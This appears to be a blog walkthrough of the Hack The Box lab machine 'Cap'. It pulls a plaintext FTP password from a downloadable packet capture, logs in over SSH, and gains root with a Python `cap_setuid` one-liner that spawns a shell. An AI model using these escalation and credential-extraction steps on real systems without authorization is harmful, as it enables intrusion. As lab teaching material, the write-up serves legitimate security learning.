---
title: "HTB: Cap"
subtitle: "Linux · Easy"
date: 2026-12-08T12:00:00+01:00
description: "A dashboard with a packet capture download. tshark found an FTP password, SSH gave a shell, and a Python capability got root."
tags: ["htb", "linux", "web", "pcap", "privesc"]
aliases: ["/posts/htb-cap/"]
draft: false
---
|  |  |
| --- | --- |
| **Platform** | Hack The Box |
| **Difficulty** | Easy |
| **Operating system** | Linux |
| **User** | nathan |
| **Skills** | PCAP analysis, SSH, Linux capabilities |

## Overview

Cap is a web box where the dashboard lets you download a network capture. The capture contains a password, and the privesc is a capability on Python.

## Enumeration

The scan showed a small set of ports. Port 80 was the web application and port 22 was SSH.

The web dashboard had a feature to download a packet capture (`0.pcap`). I downloaded it and opened it with `tshark`:

```bash
sudo tshark -r 0.pcap
```

The capture contained FTP traffic. One line showed an FTP `PASS` command in plaintext:

```text
FTP 78 Request: PASS <password>
```

FTP sends credentials in clear text. That is why the password was readable in the capture.

The username on the box was `nathan` (from the web dashboard), so I logged in over SSH:

```bash
ssh nathan@<target>
```

## Privilege escalation

I read the user flag and started looking for a root path.

```bash
getcap -r / 2>/dev/null
```

The output showed that `/usr/bin/python3.8` had the `cap_setuid` capability. A Python binary with `cap_setuid` can set its own UID to root:

```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/sh")'
```

That gave a root shell. I read the root flag.

## Why this works

Two separate issues:

- A downloadable capture exposed plaintext FTP credentials.
- `cap_setuid` on a general-purpose interpreter lets any user become root. An interpreter can call `setuid(0)` and then run a shell.

## What I take from it

- Download every PCAP, backup and log file the app offers. Files exported for "debugging" are often too sensitive.
- FTP, Telnet and HTTP basic auth are plaintext protocols. Captures will show credentials.
- Always run `getcap -r / 2>/dev/null` alongside `sudo -l` and SUID checks. Capabilities are easy to miss.

## What I'd do differently next time

I would inspect the capture with `tshark` filters (for example, `-Y ftp`) instead of reading the whole file line by line.

Machine: [HTB — Cap](https://app.hackthebox.com/machines/Cap)
